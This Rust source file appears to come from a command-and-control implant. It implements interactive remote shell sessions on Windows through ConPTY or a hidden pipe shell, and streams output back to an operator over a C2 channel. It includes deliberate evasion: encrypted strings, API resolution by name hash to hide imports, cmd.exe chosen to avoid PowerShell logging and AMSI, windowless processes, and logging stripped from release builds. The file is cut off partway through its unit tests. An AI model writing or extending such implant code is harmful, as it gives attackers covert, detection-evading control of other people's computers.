// src/agent/pty.rs
//
// Interactive PTY shell sessions (multi-session hub) for the agent.
// Each session runs a real pseudo console so full-screen and TTY-aware
// programs (ssh, REPLs, privilege prompts) work, unlike the one-shot
// `shell` command which loses cwd/env between invocations.
//
// Backends:
// - Windows: ConPTY (CreatePseudoConsole + attribute-listed process),
// with a plain-pipe fallback when ConPTY is unavailable (pre-1809).
// All Win32 entry points are lazily resolved by name hash through
// win_resolve (import-table hygiene), so no new imports appear.
// - Non-Windows: open() returns a clear error string; there is no
// pseudo-terminal backend on those builds.
//
// Wire protocol (inside CommandResponse.output):
// open reply: PTY_OPENED|<id>|<cols>|<rows> (normal reply path)
// streamed out: PTY_OUT|<id>|<b64> (intercepted server-side)
// exit notice: PTY_EXIT|<id>|<code> (intercepted server-side)
//
// Commands handled in handlers/interactive.rs:
// shell:pty_open <id> <shell> <cols> <rows>
// shell:pty_write <id> <b64>
// shell:pty_resize <id> <cols> <rows>
// shell:pty_close <id>
// shell:pty_list

use std::collections::HashMap;
use std::sync::{Mutex, OnceLock};

use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};
use tokio::sync::mpsc;

use crate::common::CommandResponse;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Tunables ───────────────────────────────────────────────────────────

/// Hard cap on concurrent PTY sessions per agent. Bounds pipe/handle and
/// thread usage against a malfunctioning or hostile operator channel.
const MAX_PTY_SESSIONS: usize = 16;
/// Read chunk size for the console output pump (backend only).
#[cfg(target_os = "windows")]
const READ_BUF: usize = 8192;

// ── Wire helpers (pure) ────────────────────────────────────────────────

/// Streamed console output chunk.
pub fn wire_pty_out(id: &str, data: &[u8]) -> String {
    format!("{}|{}|{}", aes_str!("PTY_OUT"), id, BASE64.encode(data))
}

/// Console process exit notice.
pub fn wire_pty_exit(id: &str, code: i32) -> String {
    format!("{}|{}|{}", aes_str!("PTY_EXIT"), id, code)
}

/// Immediate open acknowledgement (travels the normal reply path so the
/// server route can poll for it like any other command result).
pub fn wire_pty_opened(id: &str, cols: u16, rows: u16) -> String {
    format!("{}|{}|{}|{}", aes_str!("PTY_OPENED"), id, cols, rows)
}

/// Send one framed wire message upstream. Used from plain std threads
/// (reader/pump threads), so this uses blocking_send: it applies
/// backpressure when the C2 outbox is full and drops silently once the
/// channel is closed (agent shutting down).
pub fn send_wire(tx: &mpsc::Sender<Vec<u8>>, req_id: u64, output: String) {
    let resp = CommandResponse { request_id: req_id, output, error: String::new(), exit_code: 0 };
    if let Ok(data) = serde_json::to_vec(&resp) {
        let _ = tx.blocking_send(data);
    }
}

/// Server-assigned PTY ids ride the pipe-delimited wire format, so only a
/// strict alphabet is accepted. This also blocks command-string smuggling
/// through a crafted id.
pub fn valid_pty_id(id: &str) -> bool {
    !id.is_empty() && id.len() <= 64
        && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// Clamp terminal dimensions into sane bounds.
pub fn clamp_dimensions(cols: u16, rows: u16) -> (u16, u16) {
    (cols.clamp(16, 512), rows.clamp(8, 256))
}

/// Parse `shell:pty_open` arguments: `<id> <shell> <cols> <rows>`.
pub fn parse_open_args(args: &str) -> Result<(String, String, u16, u16), String> {
    let parts: Vec<&str> = args.split_whitespace().collect();
    if parts.len() < 4 {
        return Err(aes_str!("Usage: shell:pty_open <id> <shell> <cols> <rows>"));
    }
    let id = parts[0].to_string();
    if !valid_pty_id(&id) {
        return Err(aes_str!("invalid pty id (alphanumeric/dash, max 64 chars)"));
    }
    let shell = parts[1].to_string();
    if shell.is_empty() || shell.len() > 128 || shell.contains('|') || shell.contains('\n') {
        return Err(aes_str!("invalid shell token"));
    }
    let cols = parts[2].parse::<u16>().map_err(|_| aes_str!("invalid cols"))?;
    let rows = parts[3].parse::<u16>().map_err(|_| aes_str!("invalid rows"))?;
    let (cols, rows) = clamp_dimensions(cols, rows);
    Ok((id, shell, cols, rows))
}

/// Parse `<id> <b64>` argument pairs (shell:pty_write).
pub fn parse_id_and_b64(args: &str) -> Result<(String, Vec<u8>), String> {
    let (id, b64) = args.split_once(' ')
        .ok_or_else(|| aes_str!("Usage: shell:pty_write <id> <b64>"))?;
    if !valid_pty_id(id) {
        return Err(aes_str!("invalid pty id"));
    }
    let data = BASE64.decode(b64.trim()).map_err(|_| aes_str!("invalid base64 payload"))?;
    Ok((id.to_string(), data))
}

/// Parse `<id> <cols> <rows>` argument triples (shell:pty_resize).
pub fn parse_resize_args(args: &str) -> Result<(String, u16, u16), String> {
    let parts: Vec<&str> = args.split_whitespace().collect();
    if parts.len() != 3 || !valid_pty_id(parts[0]) {
        return Err(aes_str!("Usage: shell:pty_resize <id> <cols> <rows>"));
    }
    let cols = parts[1].parse::<u16>().map_err(|_| aes_str!("invalid cols"))?;
    let rows = parts[2].parse::<u16>().map_err(|_| aes_str!("invalid rows"))?;
    let (cols, rows) = clamp_dimensions(cols, rows);
    Ok((parts[0].to_string(), cols, rows))
}

// ── Session metadata (pure state machine) ──────────────────────────────

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PtyStatus {
    Alive,
    /// The console process exited on its own; entry kept for pty_list
    /// visibility until closed or purged.
    Exited,
}

#[derive(Clone, Debug)]
pub struct PtyMeta {
    pub id: String,
    pub shell: String,
    pub cols: u16,
    pub rows: u16,
    pub status: PtyStatus,
    pub exit_code: Option<i32>,
    pub started_at: String,
}

/// OS backend behind one session. Implementations are Windows-only; the
/// manager itself is platform-agnostic and unit-tested with a fake.
pub trait PtyBackend: Send {
    fn write(&mut self, data: &[u8]) -> Result<(), String>;
    fn resize(&mut self, cols: u16, rows: u16) -> Result<(), String>;
    fn terminate(&mut self) -> Result<(), String>;
}

struct PtySession {
    meta: PtyMeta,
    backend: Box<dyn PtyBackend>,
}

pub struct PtyManager {
    sessions: HashMap<String, PtySession>,
}

/// Convert every CR not followed by LF into LF. Windows consoles and
/// pipe-fed shells both submit an input line on LF; a bare CR (what every
/// terminal sends for Enter) is swallowed without executing, so typed
/// commands pile up on one line and the redraw looks like input
/// overwriting output.
#[cfg(target_os = "windows")]
fn cr_to_lf(data: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len() + 8);
    let mut i = 0;
    while i < data.len() {
        let b = data[i];
        if b == b'\r' && data.get(i + 1) != Some(&b'\n') {
            out.push(b'\n');
        } else {
            out.push(b);
        }
        i += 1;
    }
    out
}

impl PtyManager {
    fn new() -> Self {
        Self { sessions: HashMap::new() }
    }

    /// Open a new session: validate, spawn the OS backend, register.
    pub fn open(
        &mut self,
        id: &str,
        shell: &str,
        cols: u16,
        rows: u16,
        tx: mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<PtyMeta, String> {
        if !valid_pty_id(id) {
            return Err(aes_str!("invalid pty id"));
        }
        if self.sessions.contains_key(id) {
            return Err(aes_str!("pty id already in use"));
        }
        // Reap dead entries before enforcing the cap.
        self.sessions.retain(|_, s| s.meta.status == PtyStatus::Alive);
        if self.sessions.len() >= MAX_PTY_SESSIONS {
            return Err(aes_str!("pty session limit reached"));
        }
        let (cols, rows) = clamp_dimensions(cols, rows);
        let backend = backend::spawn(id, shell, cols, rows, tx, req_id)?;
        Ok(self.register(id, shell, cols, rows, backend))
    }

    /// Register a ready backend under a fresh id. Split from open() so the
    /// state machine is testable without an OS backend.
    fn register(
        &mut self,
        id: &str,
        shell: &str,
        cols: u16,
        rows: u16,
        backend: Box<dyn PtyBackend>,
    ) -> PtyMeta {
        let meta = PtyMeta {
            id: id.to_string(),
            shell: shell.to_string(),
            cols,
            rows,
            status: PtyStatus::Alive,
            exit_code: None,
            started_at: chrono::Utc::now().to_rfc3339(),
        };
        self.sessions.insert(id.to_string(), PtySession { meta: meta.clone(), backend });
        meta
    }

    pub fn write(&mut self, id: &str, data: &[u8]) -> Result<(), String> {
        let sess = self.sessions.get_mut(id)
            .ok_or_else(|| aes_str!("unknown pty id"))?;
        if sess.meta.status != PtyStatus::Alive {
            return Err(aes_str!("pty session has exited"));
        }
        // Input is passed to the backend RAW. Line-ending translation is
        // backend-specific and lives in the backend impls: a pipe-fed
        // shell submits on LF only (lone CR is swallowed), while a real
        // ConPTY console (PSReadLine) accepts a line on CR and does NOT
        // submit on a lone LF. Translating here broke PowerShell under
        // ConPTY; translating nowhere broke the pipe-shell fallback.
        sess.backend.write(data)
    }

    pub fn resize(&mut self, id: &str, cols: u16, rows: u16) -> Result<(), String> {
        let (cols, rows) = clamp_dimensions(cols, rows);
        let sess = self.sessions.get_mut(id)
            .ok_or_else(|| aes_str!("unknown pty id"))?;
        if sess.meta.status != PtyStatus::Alive {
            return Err(aes_str!("pty session has exited"));
        }
        sess.backend.resize(cols, rows)?;
        sess.meta.cols = cols;
        sess.meta.rows = rows;
        Ok(())
    }

    /// Operator-requested close: terminate the backend and drop the entry.
    /// The output pump still emits PTY_EXIT when it observes the pipes
    /// breaking; the server hub tolerates the duplicate.
    pub fn close(&mut self, id: &str) -> Result<PtyMeta, String> {
        let mut sess = self.sessions.remove(id)
            .ok_or_else(|| aes_str!("unknown pty id"))?;
        let _ = sess.backend.terminate();
        sess.meta.status = PtyStatus::Exited;
        Ok(sess.meta)
    }

    /// The output pump reports natural process exit here.
    pub fn note_exit(&mut self, id: &str, code: i32) {
        if let Some(sess) = self.sessions.get_mut(id) {
            sess.meta.status = PtyStatus::Exited;
            sess.meta.exit_code = Some(code);
        }
    }

    pub fn list(&self) -> Vec<PtyMeta> {
        self.sessions.values().map(|s| s.meta.clone()).collect()
    }
}

/// Process-global manager. Sessions outlive individual command handlers,
/// so they cannot hang off HandlerContext (rebuilt per command).
pub fn manager() -> &'static Mutex<PtyManager> {
    static MGR: OnceLock<Mutex<PtyManager>> = OnceLock::new();
    MGR.get_or_init(|| Mutex::new(PtyManager::new()))
}

/// Lock helper for backend pump threads reporting exit.
pub fn manager_note_exit(id: &str, code: i32) {
    if let Ok(mut m) = manager().lock() {
        m.note_exit(id, code);
    }
}

// ── Windows backend (ConPTY with raw-pipe fallback) ────────────────────

#[cfg(target_os = "windows")]
mod backend {
    use std::ffi::c_void;
    use std::sync::{Arc, Mutex, OnceLock};

    use tokio::sync::mpsc;
    use strcrypt::aes_str;
    use crate::strcrypt_rt;
    use crate::agent::injection::win_resolve::{resolve_ptr, fnv1a_32};

    use super::{send_wire, wire_pty_exit, wire_pty_out, manager_note_exit, PtyBackend, READ_BUF};

    type Handle = *mut c_void;
    type HpCon = *mut c_void;
    type Bool = i32;
    type Dword = u32;
    type HResult = i32;

    const S_OK: HResult = 0;
    const EXTENDED_STARTUPINFO_PRESENT: Dword = 0x0008_0000;
    const CREATE_UNICODE_ENVIRONMENT: Dword = 0x0000_0400;
    const PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE: usize = 0x0002_0016;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;
    const PROCESS_TERMINATE: Dword = 0x0001;

    #[repr(C)]
    #[derive(Copy, Clone)]
    struct Coord { x: i16, y: i16 }

    #[repr(C)]
    struct SecurityAttributes {
        n_length: Dword,
        lp_security_descriptor: *mut c_void,
        b_inherit_handle: Bool,
    }

    #[repr(C)]
    struct StartupInfoW {
        cb: Dword,
        lp_reserved: *mut u16,
        lp_desktop: *mut u16,
        lp_title: *mut u16,
        dw_x: Dword,
        dw_y: Dword,
        dw_x_size: Dword,
        dw_y_size: Dword,
        dw_x_count_chars: Dword,
        dw_y_count_chars: Dword,
        dw_fill_attribute: Dword,
        dw_flags: Dword,
        w_show_window: u16,
        cb_reserved2: u16,
        lp_reserved2: *mut u8,
        h_std_input: Handle,
        h_std_output: Handle,
        h_std_error: Handle,
    }

    #[repr(C)]
    struct StartupInfoExW {
        startup_info: StartupInfoW,
        lp_attribute_list: *mut c_void,
    }

    #[repr(C)]
    struct ProcessInformation {
        h_process: Handle,
        h_thread: Handle,
        dw_process_id: Dword,
        dw_thread_id: Dword,
    }

    // Lazily resolved kernel32 entry points (import-table hygiene). Each
    // wrapper returns 0/None on resolution failure so callers can fall
    // back instead of crashing on a null pointer.
    macro_rules! lazy_api {
        ($fn_name:ident, $dll:literal, $export:literal, $ty:ty) => {
            unsafe fn $fn_name() -> Option<$ty> {
                static P: OnceLock<usize> = OnceLock::new();
                let p = *P.get_or_init(|| resolve_ptr($dll, fnv1a_32($export)));
                if p == 0 { None } else { Some(std::mem::transmute::<usize, $ty>(p)) }
            }
        };
    }

    type FnCreatePipe = unsafe extern "system" fn(*mut Handle, *mut Handle, *const SecurityAttributes, Dword) -> Bool;
    type FnCreatePseudoConsole = unsafe extern "system" fn(Coord, Handle, Handle, Dword, *mut HpCon) -> HResult;
    type FnResizePseudoConsole = unsafe extern "system" fn(HpCon, Coord) -> HResult;
    type FnClosePseudoConsole = unsafe extern "system" fn(HpCon);
    type FnInitAttrList = unsafe extern "system" fn(*mut c_void, Dword, Dword, *mut usize) -> Bool;
    type FnUpdateProcAttr = unsafe extern "system" fn(*mut c_void, Dword, usize, *mut c_void, usize, *mut c_void, *mut usize) -> Bool;
    type FnDeleteAttrList = unsafe extern "system" fn(*mut c_void);
    type FnCreateProcessW = unsafe extern "system" fn(
        *const u16, *mut u16, *const SecurityAttributes, *const SecurityAttributes,
        Bool, Dword, *const c_void, *const u16, *const c_void, *mut ProcessInformation,
    ) -> Bool;
    type FnReadFile = unsafe extern "system" fn(Handle, *mut c_void, Dword, *mut Dword, *mut c_void) -> Bool;
    type FnWriteFile = unsafe extern "system" fn(Handle, *const c_void, Dword, *mut Dword, *mut c_void) -> Bool;
    type FnCloseHandle = unsafe extern "system" fn(Handle) -> Bool;
    type FnTerminateProcess = unsafe extern "system" fn(Handle, Dword) -> Bool;
    type FnGetExitCodeProcess = unsafe extern "system" fn(Handle, *mut Dword) -> Bool;
    type FnOpenProcess = unsafe extern "system" fn(Dword, Bool, Dword) -> Handle;
    type FnGetLastError = unsafe extern "system" fn() -> Dword;

    lazy_api!(create_pipe, b"kernel32.dll\0", b"CreatePipe", FnCreatePipe);
    lazy_api!(create_pseudo_console, b"kernel32.dll\0", b"CreatePseudoConsole", FnCreatePseudoConsole);
    lazy_api!(resize_pseudo_console, b"kernel32.dll\0", b"ResizePseudoConsole", FnResizePseudoConsole);
    lazy_api!(close_pseudo_console, b"kernel32.dll\0", b"ClosePseudoConsole", FnClosePseudoConsole);
    // The kernel32 forwarder chain for these three fails to resolve on
    // some hosts (observed: Server 2019-class box where the rest of the
    // kernel32 set resolves fine), so fall back to kernelbase directly.
    macro_rules! lazy_api_kb {
        ($fn_name:ident, $export:literal, $ty:ty) => {
            unsafe fn $fn_name() -> Option<$ty> {
                static P: OnceLock<usize> = OnceLock::new();
                let p = *P.get_or_init(|| {
                    let h = fnv1a_32($export);
                    let p = resolve_ptr(b"kernel32.dll\0", h);
                    if p != 0 { p } else { resolve_ptr(b"kernelbase.dll\0", h) }
                });
                if p == 0 { None } else { Some(std::mem::transmute::<usize, $ty>(p)) }
            }
        };
    }
    lazy_api_kb!(init_attr_list, b"InitializeProcThreadAttributeList", FnInitAttrList);
    lazy_api_kb!(update_proc_attr, b"UpdateProcThreadAttribute", FnUpdateProcAttr);
    lazy_api_kb!(delete_attr_list, b"DeleteProcThreadAttributeList", FnDeleteAttrList);
    lazy_api!(create_process_w, b"kernel32.dll\0", b"CreateProcessW", FnCreateProcessW);
    lazy_api!(read_file, b"kernel32.dll\0", b"ReadFile", FnReadFile);
    lazy_api!(write_file, b"kernel32.dll\0", b"WriteFile", FnWriteFile);
    lazy_api!(close_handle, b"kernel32.dll\0", b"CloseHandle", FnCloseHandle);
    lazy_api!(terminate_process, b"kernel32.dll\0", b"TerminateProcess", FnTerminateProcess);
    lazy_api!(get_exit_code_process, b"kernel32.dll\0", b"GetExitCodeProcess", FnGetExitCodeProcess);
    lazy_api!(open_process, b"kernel32.dll\0", b"OpenProcess", FnOpenProcess);
    lazy_api!(get_last_error, b"kernel32.dll\0", b"GetLastError", FnGetLastError);

    unsafe fn last_err() -> String {
        let code = get_last_error().map(|f| f()).unwrap_or(0);
        format!("{}{}", aes_str!("win32 error "), code)
    }

    unsafe fn close_h(h: Handle) {
        if !h.is_null() {
            if let Some(f) = close_handle() { f(h); }
        }
    }

    /// Map the operator's shell token to a command line. "cmd" avoids
    /// PowerShell script-block logging/AMSI visibility; anything else is
    /// passed through as a raw single-token command line.
    fn shell_command_line(shell: &str) -> String {
        match shell {
            "" | "powershell" => aes_str!("powershell.exe -NoLogo"),
            "cmd" => aes_str!("cmd.exe"),
            other => other.to_string(),
        }
    }

    // ── ConPTY ─────────────────────────────────────────────────────────

    pub struct ConPtyBackend {
        hpc: isize,
        process: isize,
        write_pipe: isize,
    }
    // Raw handles; access is serialized by PtyManager's mutex and the
    // pump thread only reads its own pipe handle.
    unsafe impl Send for ConPtyBackend {}

    impl PtyBackend for ConPtyBackend {
        fn write(&mut self, data: &[u8]) -> Result<(), String> {
            unsafe {
                let f = write_file().ok_or_else(|| aes_str!("WriteFile unresolved"))?;
                let mut written: Dword = 0;
                let ok = f(
                    self.write_pipe as Handle,
                    data.as_ptr() as *const c_void,
                    data.len() as Dword,
                    &mut written,
                    std::ptr::null_mut(),
                );
                if ok == 0 { Err(last_err()) } else { Ok(()) }
            }
        }

        fn resize(&mut self, cols: u16, rows: u16) -> Result<(), String> {
            unsafe {
                let f = resize_pseudo_console().ok_or_else(|| aes_str!("ResizePseudoConsole unresolved"))?;
                let hr = f(self.hpc as HpCon, Coord { x: cols as i16, y: rows as i16 });
                if hr == S_OK { Ok(()) } else { Err(format!("{}{:#x}", aes_str!("ResizePseudoConsole hr="), hr)) }
            }
        }

        fn terminate(&mut self) -> Result<(), String> {
            unsafe {
                if self.process != 0 {
                    if let Some(f) = terminate_process() { f(self.process as Handle, 1); }
                }
                if self.hpc != 0 {
                    if let Some(f) = close_pseudo_console() { f(self.hpc as HpCon); }
                    self.hpc = 0;
                }
                if self.write_pipe != 0 {
                    close_h(self.write_pipe as Handle);
                    self.write_pipe = 0;
                }
            }
            Ok(())
        }
    }

    impl Drop for ConPtyBackend {
        fn drop(&mut self) {
            let _ = self.terminate();
        }
    }

    unsafe fn make_pipe() -> Result<(Handle, Handle), String> {
        let f = create_pipe().ok_or_else(|| aes_str!("CreatePipe unresolved"))?;
        let sa = SecurityAttributes {
            n_length: std::mem::size_of::<SecurityAttributes>() as Dword,
            lp_security_descriptor: std::ptr::null_mut(),
            b_inherit_handle: 1,
        };
        let mut r: Handle = std::ptr::null_mut();
        let mut w: Handle = std::ptr::null_mut();
        if f(&mut r, &mut w, &sa, 0) == 0 {
            return Err(last_err());
        }
        Ok((r, w))
    }

    /// Spawn `shell` attached to a new pseudo console. On success a pump
    /// thread streams console output upstream and reports process exit.
    unsafe fn conpty_spawn(
        id: &str,
        shell: &str,
        cols: u16,
        rows: u16,
        tx: &mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<ConPtyBackend, String> {
        // Every entry point must resolve before we touch pipes.
        let f_cpc = create_pseudo_console()
            .ok_or_else(|| aes_str!("ConPTY unavailable (CreatePseudoConsole unresolved; pre-1809?)"))?;
        let f_init = init_attr_list().ok_or_else(|| aes_str!("InitializeProcThreadAttributeList unresolved"))?;
        let f_update = update_proc_attr().ok_or_else(|| aes_str!("UpdateProcThreadAttribute unresolved"))?;
        let f_delete = delete_attr_list().ok_or_else(|| aes_str!("DeleteProcThreadAttributeList unresolved"))?;
        let f_create = create_process_w().ok_or_else(|| aes_str!("CreateProcessW unresolved"))?;
        let f_read = read_file().ok_or_else(|| aes_str!("ReadFile unresolved"))?;

        let (in_rd, in_wr) = make_pipe()?;
        let (out_rd, out_wr) = match make_pipe() {
            Ok(p) => p,
            Err(e) => { close_h(in_rd); close_h(in_wr); return Err(e); }
        };

        let mut hpc: HpCon = std::ptr::null_mut();
        let hr = f_cpc(Coord { x: cols as i16, y: rows as i16 }, in_rd, out_wr, 0, &mut hpc);
        // The pseudoconsole now holds its own pipe references; our copies
        // of the console-side ends must be closed exactly once.
        close_h(in_rd);
        close_h(out_wr);
        if hr != S_OK {
            close_h(in_wr);
            close_h(out_rd);
            return Err(format!("{}{:#x}", aes_str!("CreatePseudoConsole hr="), hr));
        }

        // Cleanup guard for the multi-step init below. Only the handles we
        // still own (agent-side pipe ends + the pseudoconsole) are closed.
        let cleanup = |hpc: HpCon| {
            if !hpc.is_null() {
                if let Some(f) = close_pseudo_console() { f(hpc); }
            }
            close_h(in_wr);
            close_h(out_rd);
        };

        // Proc-thread attribute list carrying the pseudoconsole handle.
        let mut attr_size: usize = 0;
        f_init(std::ptr::null_mut(), 1, 0, &mut attr_size);
        let mut attr_buf = vec![0u8; attr_size];
        if attr_size == 0
            || f_init(attr_buf.as_mut_ptr() as *mut c_void, 1, 0, &mut attr_size) == 0
        {
            cleanup(hpc);
            return Err(last_err());
        }
        let attr_list = attr_buf.as_mut_ptr() as *mut c_void;
        if f_update(
            attr_list,
            0,
            PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
            hpc,
            std::mem::size_of::<HpCon>(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        ) == 0 {
            f_delete(attr_list);
            cleanup(hpc);
            return Err(last_err());
        }

        let mut si: StartupInfoExW = std::mem::zeroed();
        si.startup_info.cb = std::mem::size_of::<StartupInfoExW>() as Dword;
        si.lp_attribute_list = attr_list;

        let mut cmdline: Vec<u16> = shell_command_line(shell)
            .encode_utf16()
            .chain(std::iter::once(0))
            .collect();
        let mut pi: ProcessInformation = std::mem::zeroed();
        let ok = f_create(
            std::ptr::null(),
            cmdline.as_mut_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            0,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_UNICODE_ENVIRONMENT,
            std::ptr::null(),
            std::ptr::null(),
            &si as *const StartupInfoExW as *const c_void,
            &mut pi,
        );
        f_delete(attr_list);
        if ok == 0 {
            let e = last_err();
            cleanup(hpc);
            return Err(e);
        }
        close_h(pi.h_thread);

        // Output pump: read the console pipe until it breaks (process exit
        // or session close), then report the exit code upstream. Handles
        // cross the thread boundary as usize (raw pointers are !Send).
        let pump_id = id.to_string();
        let pump_tx = tx.clone();
        let out_rd_addr = out_rd as usize;
        let process_addr = pi.h_process as usize;
        std::thread::spawn(move || {
            let mut buf = vec![0u8; READ_BUF];
            loop {
                let mut n: Dword = 0;
                let ok = f_read(
                    out_rd_addr as Handle,
                    buf.as_mut_ptr() as *mut c_void,
                    buf.len() as Dword,
                    &mut n,
                    std::ptr::null_mut(),
                );
                if ok == 0 || n == 0 { break; }
                send_wire(&pump_tx, req_id, wire_pty_out(&pump_id, &buf[..n as usize]));
            }
            let mut code: Dword = 0;
            if let Some(f) = get_exit_code_process() {
                f(process_addr as Handle, &mut code);
            }
            close_h(out_rd_addr as Handle);
            close_h(process_addr as Handle);
            send_wire(&pump_tx, req_id, wire_pty_exit(&pump_id, code as i32));
            manager_note_exit(&pump_id, code as i32);
        });

        Ok(ConPtyBackend {
            hpc: hpc as isize,
            process: process_addr as isize,
            write_pipe: in_wr as isize,
        })
    }

    // ── Raw-pipe fallback (no pseudo console) ──────────────────────────
    // Pre-1809 Windows without ConPTY still gets a persistent interactive
    // pipe shell: line-oriented programs work, full-screen apps do not.

    struct RawShell {
        stdin: Arc<Mutex<std::process::ChildStdin>>,
        pid: u32,
    }

    impl PtyBackend for RawShell {
        fn write(&mut self, data: &[u8]) -> Result<(), String> {
            use std::io::Write;
            // Pipe-shell fallback: a process reading stdin as a pipe submits
            // an input line on LF only - a lone CR is swallowed by the CRT.
            // Translate lone CRs to LF HERE (CRLF pairs pass through) so
            // panel sends of "\r" still submit. ConPTY-backed sessions must
            // NOT get this: their console (PSReadLine) accepts on CR.
            let translated;
            let data = if data.contains(&b'\r') {
                translated = super::cr_to_lf(data);
                &translated
            } else {
                data
            };
            let mut stdin = self.stdin.lock().map_err(|_| aes_str!("stdin lock poisoned"))?;
            stdin.write_all(data).map_err(|e| format!("{}{}", aes_str!("pipe write: "), e))?;
            stdin.flush().map_err(|e| format!("{}{}", aes_str!("stdin flush: "), e))
        }

        fn resize(&mut self, _cols: u16, _rows: u16) -> Result<(), String> {
            Ok(()) // no console buffer to resize on plain pipes
        }

        fn terminate(&mut self) -> Result<(), String> {
            unsafe {
                if let Some(f_open) = open_process() {
                    let h = f_open(PROCESS_TERMINATE, 0, self.pid);
                    if !h.is_null() {
                        if let Some(f_term) = terminate_process() { f_term(h, 1); }
                        close_h(h);
                    }
                }
            }
            Ok(())
        }
    }

    fn raw_spawn(
        id: &str,
        shell: &str,
        tx: &mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<RawShell, String> {
        use std::os::windows::process::CommandExt;
        let cmdline = shell_command_line(shell);
        let mut parts = cmdline.split_whitespace();
        let prog = parts.next().ok_or_else(|| aes_str!("empty shell command line"))?;
        let mut cmd = std::process::Command::new(prog);
        cmd.args(parts.collect::<Vec<_>>())
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .creation_flags(CREATE_NO_WINDOW);
        let mut child = cmd.spawn()
            .map_err(|e| format!("{}{}", aes_str!("spawn failed: "), e))?;
        let pid = child.id();
        let stdout = child.stdout.take().ok_or_else(|| aes_str!("no stdout pipe"))?;
        let stderr = child.stderr.take();
        let stdin = child.stdin.take().ok_or_else(|| aes_str!("no stdin pipe"))?;

        // Pump thread owns the child: drains stdout, then waits for exit
        // and reports the code upstream.
        let pump_id = id.to_string();
        let pump_tx = tx.clone();
        std::thread::spawn(move || {
            use std::io::Read;
            let mut stdout = stdout;
            let mut child = child;
            let mut buf = [0u8; READ_BUF];
            loop {
                match stdout.read(&mut buf) {
                    Ok(0) | Err(_) => break,
                    Ok(n) => send_wire(&pump_tx, req_id, wire_pty_out(&pump_id, &buf[..n])),
                }
            }
            let code = child.wait().ok().and_then(|s| s.code()).unwrap_or(-1);
            send_wire(&pump_tx, req_id, wire_pty_exit(&pump_id, code));
            manager_note_exit(&pump_id, code);
        });

        // stderr is merged into the same output stream so pipe shells
        // behave like a console.
        if let Some(stderr) = stderr {
            let err_id = id.to_string();
            let err_tx = tx.clone();
            std::thread::spawn(move || {
                use std::io::Read;
                let mut stderr = stderr;
                let mut buf = [0u8; READ_BUF];
                loop {
                    match stderr.read(&mut buf) {
                        Ok(0) | Err(_) => break,
                        Ok(n) => send_wire(&err_tx, req_id, wire_pty_out(&err_id, &buf[..n])),
                    }
                }
            });
        }

        Ok(RawShell { stdin: Arc::new(Mutex::new(stdin)), pid })
    }

    pub fn spawn(
        id: &str,
        shell: &str,
        cols: u16,
        rows: u16,
        tx: mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<Box<dyn PtyBackend>, String> {
        unsafe {
            match conpty_spawn(id, shell, cols, rows, &tx, req_id) {
                Ok(b) => return Ok(Box::new(b)),
                Err(e) => {
                    // Fall back to plain pipes; functional but not a real
                    // console. Logged for debug builds only (agent-quiet
                    // strips this in release).
                    tracing::debug!("{}: {}", aes_str!("ConPTY failed, using pipe shell"), e);
                }
            }
        }
        raw_spawn(id, shell, &tx, req_id).map(|b| Box::new(b) as Box<dyn PtyBackend>)
    }
}

// ── Non-Windows stub ───────────────────────────────────────────────────

#[cfg(not(target_os = "windows"))]
mod backend {
    use tokio::sync::mpsc;
    use strcrypt::aes_str;
    use crate::strcrypt_rt;

    pub fn spawn(
        _id: &str,
        _shell: &str,
        _cols: u16,
        _rows: u16,
        _tx: mpsc::Sender<Vec<u8>>,
        _req_id: u64,
    ) -> Result<Box<dyn super::PtyBackend>, String> {
        Err(aes_str!("shell:pty_open requires a Windows agent (ConPTY); no pseudo-terminal backend on this platform"))
    }
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    struct FakeBackend {
        written: Vec<u8>,
        resized: Option<(u16, u16)>,
        terminated: bool,
    }
    impl PtyBackend for FakeBackend {
        fn write(&mut self, data: &[u8]) -> Result<(), String> {
            self.written.extend_from_slice(data);
            Ok(())
        }
        fn resize(&mut self, cols: u16, rows: u16) -> Result<(), String> {
            self.resized = Some((cols, rows));
            Ok(())
        }
        fn terminate(&mut self) -> Result<(), String> {
            self.terminated = true;
            Ok(())
        }
    }

    fn fake() -> Box<dyn PtyBackend> {
        Box::new(FakeBackend { written: Vec::new(), resized: None, terminated: false })
    }

    // ── id / argument validation ───────────────────────────────────────

    #[test]
    fn pty_id_rules() {
        assert!(valid_pty_id("a1b2-c3"));
        assert!(!valid_pty_id(""));
        assert!(!valid_pty_id("has space"));
        assert!(!valid_pty_id("pipe|id"));
        assert!(!valid_pty_id(&"x".repeat(65)));
    }

    #[test]
    fn open_args_parse_and_clamp() {
        let (id, shell, cols, rows) = parse_open_args("abc powershell 120 30").unwrap();
        assert_eq!((id.as_str(), shell.as_str(), cols, rows), ("abc", "powershell", 120, 30));
        // Out-of-range dimensions are clamped, not rejected.
        let (_, _, cols, rows) = parse_open_args("abc cmd 1 9999").unwrap();
        assert_eq!((cols, rows), (16, 256));
        assert!(parse_open_args("abc powershell 120").is_err());
        assert!(parse_open_args("bad|id powershell 120 30").is_err());
        assert!(parse_open_args("abc powershell xx 30").is_err());
    }

    #[test]
    fn id_and_b64_parse() {
        let (id, data) = parse_id_and_b64("abc aGVsbG8=").unwrap();
        assert_eq!(id, "abc");
        assert_eq!(data, b"hello");
        assert!(parse_id_and_b64("abc").is_err());
        assert!(parse_id_and_b64("abc !!!").is_err());
    }

    #[test]
    fn resize_args_parse() {
        let (id, cols, rows) = parse_resize_args("abc 132 43").unwrap();
        assert_eq!((id.as_str(), cols, rows), ("abc", 132, 43));
        assert!(parse_resize_args("abc 132").is_err());
